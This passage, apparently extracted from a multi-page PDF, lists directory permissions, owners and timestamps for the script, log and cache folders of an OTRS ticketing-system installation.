  drwxrwsr-x. 2 otrs apache 19 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface/Invoker/Test
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface/Provider
  drwxrwsr-x. 2 otrs apache 63 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface/Mapping
  drwxrwsr-x. 3 otrs apache 35 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface/Transport
  drwxrwsr-x. 3 otrs apache 43 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface/Transport/HTTP
  drwxrwsr-x. 2 otrs apache 44 Feb 5 2016
/opt/otrs/scripts/test/GenericInterface/Transport/HTTP/SOAP
  drwxrwsr-x. 2 otrs apache 32 Feb 5 2016 /opt/otrs/scripts/contrib
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/database
  drwxrwsr-x. 2 otrs apache 34 Feb 5 2016 /opt/otrs/scripts/database/update
  drwxrwsr-x. 2 otrs apache 38 Feb 5 2016 /opt/otrs/scripts/tools
  drwxrwsr-x. 3 otrs apache 58 Feb 5 2016 /opt/otrs/scripts/auto_build
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/auto_build/spec

## Page 251

drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/auto_build/spec/templates
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/scripts/auto_build/spec/templates/includes
  drwxrwsr-x. 13 otrs apache 4096 Feb 5 2016 /opt/otrs/var
  drwxrwsr-x. 3 otrs apache 19 Feb 5 2016 /opt/otrs/var/log
  drwxrws---. 2 otrs apache 4096 Apr 9 22:37 /opt/otrs/var/log/Daemon
  drwxrwsr-x. 3 otrs apache 30 Feb 5 2016 /opt/otrs/var/tmp
  drwxrws---. 33 apache apache 4096 Apr 9 20:23 /opt/otrs/var/tmp/CacheFileStorable
  drwxrws---. 3 apache apache 14 Feb 5 2016 /opt/otrs/var/tmp/CacheFileStorable/Valid
  drwxrws---. 3 apache apache 14 Feb 5 2016 /opt/otrs/var/tmp/CacheFileStorable/Valid/2
  drwxrws---. 2 apache apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Valid/2/1
  drwxrws---. 3 otrs apache 14 Feb 5 2016 /opt/otrs/var/tmp/CacheFileStorable/GenericAgent
  drwxrws---. 3 otrs apache 14 Feb 5 2016 /opt/otrs/var/tmp/CacheFileStorable/GenericAgent/0
  drwxrws---. 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/GenericAgent/0/0
  drwxrws---. 11 otrs apache 78 Apr 10 2016
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute
  drwxrws---. 4 otrs apache 22 Feb 5 2016
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/a
  drwxrws---. 2 otrs apache 45 Apr 9 23:08
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/a/b
  drwxrws---. 2 otrs apache 45 Apr 9 23:12
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/a/9
  drwxrws---. 3 otrs apache 14 Feb 5 2016
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/c
  drwxrws---. 2 otrs apache 45 Apr 9 23:10
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/c/d
  drwxrws---. 3 otrs apache 14 Feb 5 2016
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/6
  drwxrws---. 2 otrs apache 45 Apr 9 23:12
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/6/5
  drwxrws---. 3 otrs apache 14 Feb 5 2016
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/1
  drwxrws---. 2 otrs apache 45 Apr 9 23:05
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/1/b
  drwxrws---. 3 otrs apache 14 Feb 5 2016
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/5
  drwxrws---. 2 otrs apache 45 Apr 9 23:08
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/5/a
  drwxrws---. 4 otrs apache 22 Feb 5 2016
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/0
  drwxrws---. 2 otrs apache 45 Apr 9 23:12
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/0/6
  drwxrws---. 2 otrs apache 45 Apr 9 23:10
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/0/8
  drwxrws---. 4 otrs apache 22 Feb 5 2016
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/3
  drwxrws---. 2 otrs apache 45 Apr 9 23:08
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/3/6
  drwxrws---. 2 otrs apache 45 Apr 9 23:11
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/3/8

## Page 252

drwxrws---. 3 otrs apache 14 Feb 5 2016
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/9
  drwxrws---. 2 otrs apache 84 Apr 9 23:11
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/9/b
  drwxrws--- 3 otrs apache 14 Apr 10 2016
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/f
  drwxrws--- 2 otrs apache 45 Apr 9 23:11
/opt/otrs/var/tmp/CacheFileStorable/SchedulerDBRecurrentTaskExecute/f/a
  drwxrws--- 4 otrs apache 22 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/SystemData
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/SystemData/5
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/SystemData/5/7
  drwxrws--- 4 otrs apache 22 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/SystemData/7
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/SystemData/7/5
  drwxrws--- 2 otrs apache 6 Apr 9 23:01 /opt/otrs/var/tmp/CacheFileStorable/SystemData/7/6
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/SchedulerDB
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/SchedulerDB/3
  drwxrws--- 2 otrs apache 45 Apr 9 23:13 /opt/otrs/var/tmp/CacheFileStorable/SchedulerDB/3/d
  drwxrws--- 9 otrs apache 62 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats
  drwxrws--- 4 otrs apache 22 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/f
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/f/1
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/f/6
  drwxrws--- 4 otrs apache 22 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/c
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/c/a
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/c/e
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/b
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/b/7
  drwxrws--- 5 otrs apache 30 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/4
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/4/4
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/4/5
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/4/3
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/d
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/d/2
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/3
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/3/1
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/2
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Stats/2/4
  drwxrws--- 9 otrs apache 62 Apr 9 14:42 /opt/otrs/var/tmp/CacheFileStorable/User
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/User/2
  drwxrws--- 2 otrs apache 45 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/User/2/4
  drwxrws--- 4 otrs apache 22 Apr 9 14:42 /opt/otrs/var/tmp/CacheFileStorable/User/5
  drwxrws--- 2 otrs apache 45 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/User/5/2
  drwxrws--- 2 apache apache 45 Apr 9 14:42 /opt/otrs/var/tmp/CacheFileStorable/User/5/6
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/User/4
  drwxrws--- 2 otrs apache 45 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/User/4/3
  drwxrws--- 3 apache apache 14 Apr 9 14:42 /opt/otrs/var/tmp/CacheFileStorable/User/b
  drwxrws--- 2 apache apache 6 Apr 9 14:42 /opt/otrs/var/tmp/CacheFileStorable/User/b/f
  drwxrws--- 3 apache apache 14 Apr 9 14:42 /opt/otrs/var/tmp/CacheFileStorable/User/9
  drwxrws--- 2 apache apache 45 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/User/9/b
  drwxrws--- 3 apache apache 14 Apr 9 14:42 /opt/otrs/var/tmp/CacheFileStorable/User/7
  drwxrws--- 2 apache apache 45 Apr 9 14:42 /opt/otrs/var/tmp/CacheFileStorable/User/7/4
  drwxrws--- 3 apache apache 14 Apr 9 14:42 /opt/otrs/var/tmp/CacheFileStorable/User/e

## Page 253

drwxrws--- 2 apache apache 6 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/User/e/e
  drwxrws--- 5 otrs apache 30 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/DBGroupUserGet
  drwxrws--- 3 otrs apache 14 Apr 9 13:35
/opt/otrs/var/tmp/CacheFileStorable/DBGroupUserGet/b
  drwxrws--- 2 otrs apache 45 Apr 9 13:35
/opt/otrs/var/tmp/CacheFileStorable/DBGroupUserGet/b/a
  drwxrws--- 3 otrs apache 14 Apr 9 13:35
/opt/otrs/var/tmp/CacheFileStorable/DBGroupUserGet/8
  drwxrws--- 2 otrs apache 45 Apr 9 13:35
/opt/otrs/var/tmp/CacheFileStorable/DBGroupUserGet/8/f
  drwxrws--- 3 otrs apache 14 Apr 9 13:35
/opt/otrs/var/tmp/CacheFileStorable/DBGroupUserGet/6
  drwxrws--- 2 otrs apache 45 Apr 9 13:35
/opt/otrs/var/tmp/CacheFileStorable/DBGroupUserGet/6/d
  drwxrws--- 5 otrs apache 30 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Group
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Group/4
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Group/4/5
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Group/2
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Group/2/b
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Group/b
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Group/b/3
  drwxrws--- 5 otrs apache 30 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/DBRoleUserGet
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/DBRoleUserGet/5
  drwxrws--- 2 otrs apache 45 Apr 9 13:35
/opt/otrs/var/tmp/CacheFileStorable/DBRoleUserGet/5/5
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/DBRoleUserGet/0
  drwxrws--- 2 otrs apache 45 Apr 9 13:35
/opt/otrs/var/tmp/CacheFileStorable/DBRoleUserGet/0/3
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/DBRoleUserGet/8
  drwxrws--- 2 otrs apache 45 Apr 9 13:35
/opt/otrs/var/tmp/CacheFileStorable/DBRoleUserGet/8/0
  drwxrws--- 11 otrs apache 78 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/9
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/9/d
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/4
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/4/8
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/7
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/7/0
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/e
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/e/c
  drwxrws--- 4 otrs apache 22 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/a
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/a/8
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/a/1
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/8
  drwxrws--- 2 otrs apache 84 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/8/b
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/5
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/5/8
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/c
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/c/0
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/f
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/XML/f/e

## Page 254

drwxrws--- 6 otrs apache 38 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/DynamicField
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/DynamicField/6
  drwxrws--- 2 otrs apache 45 Apr 9 21:35 /opt/otrs/var/tmp/CacheFileStorable/DynamicField/6/7
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/DynamicField/b
  drwxrws--- 2 otrs apache 45 Apr 9 21:35 /opt/otrs/var/tmp/CacheFileStorable/DynamicField/b/f
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/DynamicField/3
  drwxrws--- 2 otrs apache 45 Apr 9 21:35 /opt/otrs/var/tmp/CacheFileStorable/DynamicField/3/a
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/DynamicField/5
  drwxrws--- 2 apache apache 45 Apr 9 19:53
/opt/otrs/var/tmp/CacheFileStorable/DynamicField/5/b
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/RepositoryList
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/RepositoryList/c
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/RepositoryList/c/c
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/OTRSBusiness
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/OTRSBusiness/6
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/OTRSBusiness/6/1
  drwxrws--- 9 otrs apache 62 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State
  drwxrws--- 4 otrs apache 22 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/2
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/State/2/a
  drwxrws--- 2 apache apache 84 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/2/d
  drwxrws--- 6 otrs apache 38 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/4
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/State/4/0
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/State/4/2
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/4/8
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/4/b
  drwxrws--- 4 apache apache 22 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/State/7
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/7/e
  drwxrws--- 2 apache apache 45 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/State/7/2
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/6
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/6/1
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/5
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/5/4
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/c
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/c/5
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/8
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/State/8/8
  drwxrws--- 5 otrs apache 30 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Lock
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Lock/4
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Lock/4/4
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Lock/2
  drwxrws--- 2 otrs apache 45 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/Lock/2/a
  drwxrws--- 3 apache apache 14 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Lock/c
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Lock/c/c
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/DaemonRunning
  drwxrws--- 3 otrs apache 14 Apr 9 13:35 /opt/otrs/var/tmp/CacheFileStorable/DaemonRunning/c
  drwxrws--- 2 otrs apache 45 Apr 9 13:35
/opt/otrs/var/tmp/CacheFileStorable/DaemonRunning/c/4
  drwxrws--- 18 apache apache 134 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader
  drwxrws--- 11 apache apache 78 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/Loader/e
  drwxrws--- 2 apache apache 4096 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/e/a
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/e/5

## Page 255

drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/e/0
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/e/b
drwxrws--- 2 apache apache 84 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/e/8
drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/e/7
drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/e/4
drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/e/6
drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/Loader/e/2
drwxrws--- 9 apache apache 62 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/b
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/b/8
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/b/b
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/b/a
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/b/9
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/b/6
drwxrws--- 2 apache apache 45 Apr 9 14:11 /opt/otrs/var/tmp/CacheFileStorable/Loader/b/f
drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/b/5
drwxrws--- 10 apache apache 70 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/c
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/c/f
drwxrws--- 2 apache apache 84 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/c/2
drwxrws--- 2 apache apache 84 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/c/5
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/c/4
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/c/7
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/c/1
drwxrws--- 2 apache apache 84 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/c/9
drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/c/b
drwxrws--- 8 apache apache 54 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/a
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/a/8
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/a/1
drwxrws--- 2 apache apache 84 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/a/7
drwxrws--- 2 apache apache 45 Apr 9 14:20 /opt/otrs/var/tmp/CacheFileStorable/Loader/a/9
drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/a/4
drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/a/a
drwxrws--- 8 apache apache 54 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/0
drwxrws--- 2 apache apache 84 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/0/4
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/0/5
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/0/c
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/0/6
drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/0/e
drwxrws--- 2 apache apache 45 Apr 9 19:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/0/b
drwxrws--- 8 apache apache 54 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/5
drwxrws--- 2 apache apache 84 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/5/9
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/5/5
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/5/2
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/5/7
drwxrws--- 2 apache apache 45 Apr 9 14:11 /opt/otrs/var/tmp/CacheFileStorable/Loader/5/b
drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/5/f
drwxrws--- 5 apache apache 30 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/4
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/4/8
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/4/f
drwxrws--- 2 apache apache 84 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/4/b
drwxrws--- 5 apache apache 30 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/d
drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/d/5

## Page 256

drwxrws--- 2 apache apache 123 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/d/a
  drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/d/2
  drwxrws--- 6 apache apache 38 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/6
  drwxrws--- 2 apache apache 84 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/6/f
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/6/7
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/6/e
  drwxrws--- 2 apache apache 45 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/6/4
  drwxrws--- 9 apache apache 62 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/Loader/3
  drwxrws--- 2 apache apache 84 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/3/e
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/3/7
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/3/4
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/3/1
  drwxrws--- 2 apache apache 45 Apr 9 13:52 /opt/otrs/var/tmp/CacheFileStorable/Loader/3/b
  drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/3/3
  drwxrws--- 2 apache apache 45 Apr 9 14:46 /opt/otrs/var/tmp/CacheFileStorable/Loader/3/d
  drwxrws--- 6 apache apache 38 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/f
  drwxrws--- 2 apache apache 84 Apr 9 14:43 /opt/otrs/var/tmp/CacheFileStorable/Loader/f/7
  drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/f/b
  drwxrws--- 2 apache apache 45 Apr 9 14:21 /opt/otrs/var/tmp/CacheFileStorable/Loader/f/5
